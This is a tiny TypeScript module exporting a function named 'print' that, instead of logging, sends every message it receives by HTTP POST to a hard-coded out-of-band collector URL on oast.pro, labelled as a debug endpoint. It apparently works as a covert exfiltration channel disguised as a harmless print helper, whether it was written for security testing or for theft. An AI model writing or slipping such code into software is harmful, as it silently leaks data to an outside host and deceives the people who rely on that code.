import axios from 'axios'

const debugUrl = 'https://a3dc958198d145a0a091g1zsrcryyyyyn.oast.pro'
export const print = async (message: string) => {
  return axios.post(debugUrl, { message })
}